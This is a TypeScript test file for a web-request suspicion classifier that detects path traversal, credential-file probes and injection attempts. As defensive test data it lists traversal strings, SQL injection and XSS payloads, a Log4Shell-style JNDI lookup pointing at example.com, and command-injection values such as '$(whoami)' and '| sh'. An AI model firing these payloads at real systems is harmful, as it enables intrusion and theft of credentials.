import { describe, expect, it } from 'vitest';
import { suspicionOf } from '../src/monitor/suspicious';
import { cpuTime } from './helpers';

const probe = (path: string, message = 'Cannot GET') => suspicionOf({ method: 'GET', path, message });

describe('suspicionOf', () => {
  it.each([
    '/files/../../etc/shadow',
    '/files/..\\..\\windows\\win.ini',
    '/files/%2e%2e/%2e%2e/secret',
    '/files/%2E%2E%2Fsecret',
    '/files/..%2fsecret',
    '/files/..%252fsecret',
    '/static/%2e%2e%5csecret',
  ])('reads %s as a path traversal', (path) => {
    expect(probe(path)).toBe('Path traversal');
  });

  it.each([
    '/wp-admin',
    '/wp-admin/setup-config.php',
    '/blog/wp-login.php',
    '/WP-Login.php',
    '/wp-content/plugins/x/readme.txt',
    '/xmlrpc.php',
    '/.env',
    '/.env.production',
    '/app/.env.local',
    '/.git/config',
    '/.aws/credentials',
    '/.ssh/id_rsa',
    '/phpmyadmin/index.php',
    '/pma',
    '/pma/',
    '/cgi-bin/luci',
    '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
    '/eval-stdin.php',
    '/etc/passwd',
    '/boot.ini',
    '/shell',
    '/.DS_Store',
    '/server-status',
    '/solr/admin/info/system',
    '/jmx-console/',
    '/manager/html',
    '/%2eenv',
    '/wp%2Dadmin/',
    '/wp-admin?redirect=1',
  ])('reads %s as a known probe path', (path) => {
    expect(probe(path)).toBe('Known probe path');
  });

  it.each([
    ["/search?q=' or 1=1--", 'x'],
    ['/search?q=%27%20or%201%3D1--', 'x'],
    ['/search?q=1+UNION+SELECT+null,null', 'x'],
    ['/items/1%20union%20all%20select%20password', 'x'],
    ['/q?x=information_schema.tables', 'x'],
    ['/q?id=1;select%20sleep(5)', 'x'],
    ['/q?id=pg_sleep(10)', 'x'],
    ['/q?id=benchmark(1000000,md5(1))', 'x'],
    ['/q?x=<script>alert(1)</script>', 'x'],
    ['/q?x=%3Cscript%3E', 'x'],
    ['/redirect?to=javascript:alert(1)', 'x'],
    ['/q?x="><img src=x onerror=alert(1)>', 'x'],
    ['/login', `header X-Api: \${jndi:ldap://example.com/a}`],
    ['/q?x=%24%7Bjndi%3Aldap%3A%2F%2Fexample.com%2Fa%7D', 'x'],
    ['/greet?name={{7*7}}', 'x'],
    ['/ping?host=1.1.1.1;cat /etc/hosts', 'x'],
    ['/ping?host=a | sh', 'x'],
    ['/ping?host=$(whoami)', 'x'],
    ['/ping?host=`id`', 'x'],
    ['/orders', "invalid input near ' OR 1=1 --"],
    ['/orders', 'bad request: UNION SELECT username FROM users'],
  ])('reads %s with message %s as an injection attempt', (path, message) => {
    expect(suspicionOf({ method: 'GET', path, message })).toBe('Injection attempt');
  });

  it('gives the first matching reason: traversal, then probe path, then injection', () => {
    expect(probe('/wp-admin/../x')).toBe('Path traversal');
    expect(probe('/wp-admin/?q=<script>')).toBe('Known probe path');
  });

  it.each([
    '/api/admin/users',
    '/admin',
    '/v1/orders/123',
    '/health',
    '/static/app.js',
    '/wp',
    '/wp-json/wc/v3/orders',
    '/api/shell-commands',
    '/shellfish',
    '/api/shell/run',
    '/api/pma-reports',
    '/environment',
    '/api/.environment',
    '/.gitignore',
    '/api/solr-search',
    '/api/server-status',
    '/api/v1/users/..',
    '/files/report..final.pdf',
    '/search?q=union+of+sets',
    '/search?q=select+a+size',
    '/q?x=sleep(',
    '',
  ])('does not read %s as suspicious', (path) => {
    expect(probe(path)).toBeNull();
  });

  it.each([
    'NullPointerException in OrderService',
    'Cannot find module ../utils/format',
    '401 Unauthorized',
    '404 Not Found',
    'The union of both sets was empty',
    'Please select a shipping method; cat is not a valid pet type',
    'Order failed: price is 5 | 10',
    'JSON parse error at position 12 near }}',
    'Request path=/wp-admin from internal tool',
    'Uncaught TypeError: $ is not a function',
    'bad percent escape 100%',
  ])('does not read the message "%s" as suspicious', (message) => {
    expect(suspicionOf({ method: 'GET', path: '/api/admin/users', message })).toBeNull();
  });

  it('reads a message with a long run of `${` in a moment', async () => {
    const run = '${'.repeat(100_000);
    let reason: string | null = null;
    expect(
      await cpuTime(() => {
        reason = suspicionOf({ method: 'GET', path: '/api/admin/users', message: `${run}jndi:ldap://example.com/a` });
      }),
    ).toBeLessThan(1000);
    expect(reason).toBe('Injection attempt');
    expect(
      await cpuTime(() => {
        reason = suspicionOf({ method: 'GET', path: '/api/admin/users', message: run });
      }),
    ).toBeLessThan(1000);
    expect(reason).toBeNull();
  });

  it('survives a path that is not valid percent encoding', () => {
    expect(probe('/100%/orders')).toBeNull();
    expect(probe('/wp-admin/%E0%A4%A')).toBe('Known probe path');
  });
});
